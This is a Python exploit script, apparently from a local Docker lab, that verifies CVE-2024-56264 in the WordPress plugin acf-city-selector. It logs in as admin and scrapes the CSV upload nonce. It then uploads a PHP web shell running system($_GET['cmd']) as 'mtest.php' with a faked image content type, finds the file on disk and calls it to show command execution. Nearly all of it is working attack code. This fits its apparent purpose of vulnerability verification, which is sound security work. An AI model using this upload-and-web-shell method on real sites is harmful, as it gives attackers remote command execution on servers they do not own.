#!/usr/bin/env python3
"""CVE-2024-56264: uji upload CSV import dengan nonce yang benar, cari file di mana pun."""
import os, re, sys, json, time, shutil, subprocess, urllib.request, urllib.parse, http.cookiejar
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import up, seed, down, ACTIVE

CVE, SLUG = "CVE-2024-56264", "acf-city-selector"
d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{CVE}"
subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
root = subs[0] if subs else d
shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
shutil.copytree(root, os.path.join(ACTIVE, "plugin"))
ok, err = up(8095, SLUG)
if not ok:
    print("COMPOSE_FAIL", err); down(); sys.exit(1)
time.sleep(14); seed(8095, SLUG)

base = "http://127.0.0.1:8095"
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.addheaders = [("User-Agent", "Mozilla/5.0")]

# login
data = urllib.parse.urlencode({"log": "admin", "pwd": "adminpass", "wp-submit": "Log In",
                               "redirect_to": f"{base}/wp-admin/", "testcookie": "1"}).encode()
op.open(base + "/wp-login.php", data=data)
print("login cookies:", any("wordpress_logged_in" in c.name for c in cj))

# get dashboard page + nonce
page = op.open(base + "/wp-admin/options-general.php?page=acfcs-dashboard").read().decode("utf-8", "replace")
nonces = re.findall(r'name="acfcs_upload_csv_nonce"\s+value="([a-f0-9]{10})"', page)
nonces += re.findall(r'acfcs_upload_csv_nonce[^"]*"\s+value="([a-f0-9]{10})"', page)
nonces += re.findall(r'name="_wpnonce"\s+value="([a-f0-9]{10})"', page)
print("nonces found:", set(nonces))

# upload CSV as PHP
boundary = "----lab" + os.urandom(4).hex()
payload = b'<?php echo "MARK9f3"; system($_GET["cmd"] ?? "id"); ?>'
parts = []
def field(k, v):
    parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
for k, v in [("acfcs_upload_csv_nonce", nonces[0] if nonces else ""),
             ("MAX_FILE_SIZE", "1024000")]:
    field(k, v)
parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="acfcs_csv_upload"; filename="mtest.php"\r\nContent-Type: image/jpeg\r\n\r\n'.encode()
             + payload + b'\r\n')
parts.append(f'--{boundary}--\r\n'.encode())
req = urllib.request.Request(base + "/wp-admin/options-general.php?page=acfcs-dashboard",
                             data=b"".join(parts), method="POST")
req.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
req.add_header("Referer", base + "/wp-admin/options-general.php?page=acfcs-dashboard")
req.add_header("Origin", base)
r = op.open(req, timeout=20)
body = r.read().decode("utf-8", "replace")
print("upload status:", r.status)
# find file references in response
found_paths = set(re.findall(r'uploads/([^"\']+\.php)', body))
print("php refs in response:", found_paths)

# scan whole docroot for new php
disk = subprocess.run(["sudo", "-A", "docker", "compose", "exec", "-T", "wp", "sh", "-c",
                       "find /var/www/html -name '*.php' -newermt '-10 minutes' 2>/dev/null | grep -v wp-admin | grep -v wp-includes | grep -v wp-content/plugins | grep -v wp-config"],
                      env=dict(os.environ, SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass"),
                      cwd=ACTIVE, capture_output=True, text=True, timeout=60)
files = [l.strip() for l in (disk.stdout or "").splitlines() if l.strip()]
print("new php:", files)
for fp in files:
    webp = fp.replace("/var/www/html", "")
    try:
        rr = urllib.request.urlopen(f"{base}{webp}?cmd=id", timeout=8)
        b = rr.read().decode("utf-8", "replace")
        m = re.search(r"uid=\d+\([^)]+\)", b)
        if m:
            print("PROOF:", json.dumps({"path": webp, "uid": m.group(0)}))
            break
    except Exception:
        pass
down()